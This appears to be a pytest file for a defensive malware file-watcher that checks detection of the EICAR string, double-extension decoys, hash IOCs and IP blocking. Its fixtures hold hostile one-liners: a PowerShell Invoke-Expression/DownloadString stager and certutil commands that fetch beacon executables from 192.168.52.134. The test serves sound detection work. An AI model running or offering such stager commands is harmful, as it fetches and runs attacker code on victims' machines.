from __future__ import annotations

import hashlib
import importlib.util
import json
from pathlib import Path

from globalban.config import (
    ActionsConfig,
    AppConfig,
    DetectionConfig,
    PolicyConfig,
    load_config,
)
from globalban.detection.file_watcher import (
    FileDeliveryWatcher,
    FileScanFinding,
    load_sha256_iocs,
    scan_bytes,
    scan_file,
)


def _load_live_monitor():
    root = Path(__file__).resolve().parents[1]
    spec = importlib.util.spec_from_file_location("live_monitor_fw_test", root / "live_monitor.py")
    assert spec is not None and spec.loader is not None
    mod = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(mod)
    return mod


def test_scan_file_detects_eicar_powershell_stager_and_double_extension(tmp_path: Path) -> None:
    # Test EICAR in-memory via scan_bytes so Windows Defender Real-Time Protection never quarantines pytest temp files
    eicar_bytes = (
        b"X5O!P%@AP[4\\PZX54(P^)7CC)7}$"
        + b"EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*"
    )
    eicar_res = scan_bytes(tmp_path / "eicar_test.txt", eicar_bytes)
    assert eicar_res is not None
    assert eicar_res.score == 100
    assert "SHA256_THREAT_INTEL_MATCH" in eicar_res.matched_rules
    assert "YARA_EICAR_TEST_SIGNATURE" in eicar_res.matched_rules
    assert "T1204.002" in eicar_res.mitre_techniques

    ps_file = tmp_path / "stage_drop.ps1"
    ps_file.write_text(
        "$c = New-Object Net.WebClient; Invoke-Expression ($c.DownloadString('http://192.168.52.134/p.ps1'))",
        encoding="utf-8",
    )
    ps_res = scan_file(ps_file)
    assert ps_res is not None
    assert ps_res.score >= 80
    assert "YARA_POWERSHELL_OBFUSCATED_STAGER" in ps_res.matched_rules

    decoy_file = tmp_path / "invoice_2026.pdf.exe"
    decoy_file.write_bytes(b"MZ\x90\x00dummy-pe-header")
    decoy_res = scan_file(decoy_file)
    assert decoy_res is not None
    assert decoy_res.score >= 85
    assert "HEUR_DOUBLE_EXTENSION_MASQUERADE" in decoy_res.matched_rules
    assert "T1036.007" in decoy_res.mitre_techniques


def test_scan_file_ignores_benign_documents_and_supports_custom_sha256_ioc(tmp_path: Path) -> None:
    benign = tmp_path / "meeting_notes.txt"
    benign.write_text("Lich hop nhom do an thu 5 luc 9h00.\n", encoding="utf-8")
    assert scan_file(benign) is None

    custom_payload = tmp_path / "custom_sample.bin"
    custom_payload.write_bytes(b"custom-lab-malware-sample-2026")
    digest = hashlib.sha256(custom_payload.read_bytes()).hexdigest()

    ioc_file = tmp_path / "malware_iocs.json"
    ioc_file.write_text(json.dumps({"sha256": {digest: "Lab-Custom-Dropper"}}), encoding="utf-8")
    iocs = load_sha256_iocs(ioc_file=ioc_file)

    hit = scan_file(custom_payload, sha256_iocs=iocs)
    assert hit is not None
    assert hit.score == 100
    assert hit.threat_name == "Lab-Custom-Dropper"


def test_file_delivery_watcher_ignores_seeded_files_and_alerts_live_monitor_on_new_drop(
    tmp_path: Path,
) -> None:
    drop_dir = tmp_path / "Downloads"
    drop_dir.mkdir()

    # Pre-existing file before watcher starts must NOT trigger an alert
    old_script = drop_dir / "old_dropper.ps1"
    old_script.write_text(
        "certutil.exe -urlcache -split -f http://192.168.52.134/old.exe C:\\Users\\Public\\old.exe",
        encoding="utf-8",
    )

    live_monitor = _load_live_monitor()
    alerts_file = tmp_path / "live-alerts.jsonl"
    cfg = AppConfig(
        detection=DetectionConfig(
            baseline_path=str(tmp_path / "baseline.json"),
            behavior_state_path=str(tmp_path / "behavior.json"),
        ),
        policy=PolicyConfig(
            allowlist=("127.0.0.1", "::1"),
            block_private_addresses=False,
        ),
        actions=ActionsConfig(dry_run=True),
    )
    engine = live_monitor.LiveMonitorEngine(
        config=cfg,
        live_enforce=False,
        baseline_path=tmp_path / "baseline.json",
        live_alerts_path=alerts_file,
        action_audit_path=tmp_path / "audit.jsonl",
        dynamic_sigma_rules_path=tmp_path / "dynamic_sigma.yml",
        quiet=True,
    )

    triggered: list[dict] = []
    watcher = FileDeliveryWatcher(
        watch_dirs=[drop_dir],
        on_finding=lambda f: triggered.append(engine.process_file_finding(f) or {}),
    )
    assert watcher.scan_once() == []  # first call seeds existing files
    assert triggered == []

    # Simulate Red Team dropping a new payload file without executing it
    new_drop = drop_dir / "payload_from_vmware.ps1"
    new_drop.write_text(
        "certutil.exe -urlcache -split -f http://192.168.52.134:8000/beacon.exe C:\\Users\\Public\\b.exe",
        encoding="utf-8",
    )
    findings = watcher.scan_once()
    assert len(findings) == 1
    assert len(triggered) == 1
    assert triggered[0]["event"] == "LIVE_ALERT"
    assert triggered[0]["source_channel"] == "file_watcher"
    assert triggered[0]["score"] >= 80
    assert "T1105" in triggered[0]["mitre_attack"]

    # Also test MOTW source_ip blocking via PolicyGuard
    motw_finding = FileScanFinding(
        path=str(drop_dir / "stage.exe"),
        sha256="a" * 64,
        size_bytes=1024,
        score=95,
        threat_name="Network-Delivered Executable/Script (MOTW)",
        matched_rules=("HEUR_MOTW_NETWORK_PAYLOAD",),
        mitre_techniques=("T1105",),
        reasons=("File thực thi/script vừa tải qua mạng từ http://192.168.52.134:8000/stage.exe",),
        zone_id="3",
        host_url="http://192.168.52.134:8000/stage.exe",
        source_ip="192.168.52.134",
    )
    motw_alert = engine.process_file_finding(motw_finding)
    assert motw_alert is not None
    assert motw_alert["source_ip"] == "192.168.52.134"
    block_actions = [a for a in motw_alert["prevention_actions"] if a["action_type"] == "block_ip"]
    assert block_actions and block_actions[0]["target"] == "192.168.52.134"
    assert block_actions[0]["status"] == "prevented_dry_run"


def test_config_loads_file_watcher_section(tmp_path: Path) -> None:
    cfg_file = tmp_path / "config.yaml"
    cfg_file.write_text(
        """
file_watcher:
  enabled: true
  poll_interval_seconds: 1.5
  ioc_file: config/malware_iocs.json
  watch_dirs:
    - C:\\Users\\Public
  sha256_iocs:
    - 275a021bbfb6489e54d471899f7db9d1663fc695ec2fe2a2c4538aabf651fd0f:EICAR
""",
        encoding="utf-8",
    )
    cfg = load_config(cfg_file)
    assert cfg.file_watcher.enabled is True
    assert cfg.file_watcher.poll_interval_seconds == 1.5
    assert cfg.file_watcher.watch_dirs == ("C:\\Users\\Public",)
    assert len(cfg.file_watcher.sha256_iocs) == 1


def test_benign_temp_script_ignored_and_sequence_preserves_calibrated_score(tmp_path: Path) -> None:
    from globalban.detection.sequence import SequenceCorrelator

    # Benign .ps1 created by Windows/VSCode in AppData\Local\Temp must NOT trigger a false positive
    temp_dir = tmp_path / "AppData" / "Local" / "Temp"
    temp_dir.mkdir(parents=True)
    benign_temp_ps1 = temp_dir / "vscode_env_probe.ps1"
    benign_temp_ps1.write_text("Write-Output 'hello world'\n", encoding="utf-8")
    assert scan_file(benign_temp_ps1) is None

    # A malicious YARA payload inside Temp MUST still be caught
    malicious_temp_ps1 = temp_dir / "stager.ps1"
    malicious_temp_ps1.write_text(
        "certutil.exe -urlcache -split -f http://192.168.52.134/beacon.exe C:\\Users\\Public\\b.exe",
        encoding="utf-8",
    )
    mal_hit = scan_file(malicious_temp_ps1)
    assert mal_hit is not None
    assert mal_hit.score == 80

    # A plain payload drop in Downloads gets calibrated score=65 (HIGH), NOT double-counted to 100 (CRITICAL)
    dl_dir = tmp_path / "Downloads"
    dl_dir.mkdir()
    plain_drop = dl_dir / "tool.ps1"
    plain_drop.write_text("Write-Output 'dropped script'\n", encoding="utf-8")
    dl_hit = scan_file(plain_drop)
    assert dl_hit is not None
    assert dl_hit.score == 65

    correlator = SequenceCorrelator(window_seconds=300)
    cand = correlator.add(dl_hit.to_windows_event(host="DESKTOP-LAB", username="MAIN"))
    assert cand is not None
    assert cand.score == 65

